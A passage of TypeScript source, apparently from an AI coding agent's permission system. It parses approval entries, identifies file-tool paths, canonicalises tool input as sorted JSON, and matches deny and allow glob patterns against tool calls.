 * Null when it does not parse: the engine refuses such an entry rather than skip it.
 */
export function parseApprovalEntry(entry: string): { tool: string; pattern?: string } | null {
  const m = APPROVAL_ENTRY.exec(entry);
  if (!m || UNPRINTABLE.test(entry)) return null;
  const pattern = m[2];
  if (pattern !== undefined) {
    let depth = 0;
    for (const c of pattern) {
      depth += c === "(" ? 1 : c === ")" ? -1 : 0;
      if (depth < 0) return null;
    }
    if (depth !== 0) return null;
  }
  return { tool: m[1]!, ...(pattern !== undefined ? { pattern } : {}) };
}

/** The tools whose `path` is what they act on, so it is what their rules read. On any other tool `path` is one more
 *  argument, and the model writes the input. */
const FILE_TOOLS = new Set(["Read", "Write", "Edit", "Glob", "Grep", "List", "Lsp"]);

/** A builtin file tool's path; undefined for every other tool. */
export function filePathOf(req: Pick<PermissionRequest, "toolName" | "input">): string | undefined {
  return FILE_TOOLS.has(req.toolName) && typeof req.input.path === "string" ? req.input.path : undefined;
}

/** What a call is read by outside a rule (a judge, an `--answers` policy, a line about it): its command, a file tool's
 *  path, or its whole input. */
export function callSubject(req: Pick<PermissionRequest, "toolName" | "input">): string {
  if (req.toolName === "Bash") return String(req.input.command ?? "");
  return filePathOf(req) ?? canonicalInput(req.input);
}

/** JSON with its keys sorted at every depth: one form for an input, whatever order a call sent it in. */
export function canonicalInput(input: unknown): string {
  return JSON.stringify(input, (_key, value: unknown) =>
    value !== null && typeof value === "object" && !Array.isArray(value)
      ? Object.fromEntries(Object.entries(value).sort(([a], [b]) => (a < b ? -1 : a > b ? 1 : 0)))
      : value,
  );
}

/** The input keys `tool` does not declare. A tool with no `declaredArgs` takes its input as it comes. */
export function undeclaredArgs(tool: { declaredArgs?: ReadonlySet<string> } | undefined, input: Record<string, unknown>): string[] {
  const declared = tool?.declaredArgs;
  return declared ? Object.keys(input).filter((k) => !declared.has(k)) : [];
}

/** The forms a pattern may match: canonical, one form whatever order a call used, and as sent, for a rule written that
 *  way. A pattern anchored on a key that does not sort first still depends on the order sent; a deny should not anchor. */
function inputForms(req: PermissionRequest): string[] {
  return [canonicalInput(req.input), JSON.stringify(req.input)];
}

/** A deny rule or approval entry's argument pattern against a tool other than Bash: as `ruleMatch` answers. */
function argumentHit(pattern: string, req: PermissionRequest): string | null {
  const path = filePathOf(req);
  if (path !== undefined) return globMatch(pattern, path) ? "" : null;
  if (req.undeclaredArgs?.length) return `arguments the tool does not declare: ${req.undeclaredArgs.map(shownKey).join(", ").slice(0, 200)}`;
  // Every key here is one the tool takes, so a deny written against its `path` still holds. An allow gets no such form:
  // it would admit the call on one argument and leave the rest unread.
  const forms = typeof req.input.path === "string" ? [...inputForms(req), req.input.path] : inputForms(req);
  return forms.some((f) => globMatch(pattern, f)) ? "" : null;
}

/** The model wrote this key, and the reason reaches a person: only a plain name is repeated. */
function shownKey(key: string): string {
  return /^[A-Za-z0-9_.-]{1,64}$/.test(key) ? key : "(unnamed)";
}

/**
 * Whether some string matches both `pattern` (its `*` any string) and `subject` (its UNKNOWN any string): the two
 * wildcards' languages intersect. Every other character is literal on both sides, as in globMatch.
 */
export function globOverlap(pattern: string, subject: string): boolean {
  const p = [...pattern];
  const q = [...subject];
  // can[i][j]: pattern from i and subject from j can still meet
  const can: boolean[][] = Array.from({ length: p.length + 1 }, () => new Array<boolean>(q.length + 1).fill(false));
  for (let i = p.length; i >= 0; i--) {
    for (let j = q.length; j >= 0; j--) {
      if (i === p.length && j === q.length) can[i]![j] = true;
      else if (i < p.length && p[i] === "*") can[i]![j] = can[i + 1]![j]! || (j < q.length && can[i]![j + 1]!);
      else if (j < q.length && q[j] === UNKNOWN) can[i]![j] = can[i]![j + 1]! || (i < p.length && can[i + 1]![j]!);
      else can[i]![j] = i < p.length && j < q.length && p[i] === q[j] && can[i + 1]![j + 1]!;
    }
  }
  return can[0]![0]!;
}

export function globMatch(pattern: string, value: string): boolean {
  // `s`: a wildcard spans every character, or one line-breaking character in a value would hide the rest from a rule.
  const re = new RegExp(
    `^${pattern.replace(/[.+?^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*")}$`,
    "s",
  );
  return re.test(value);
}
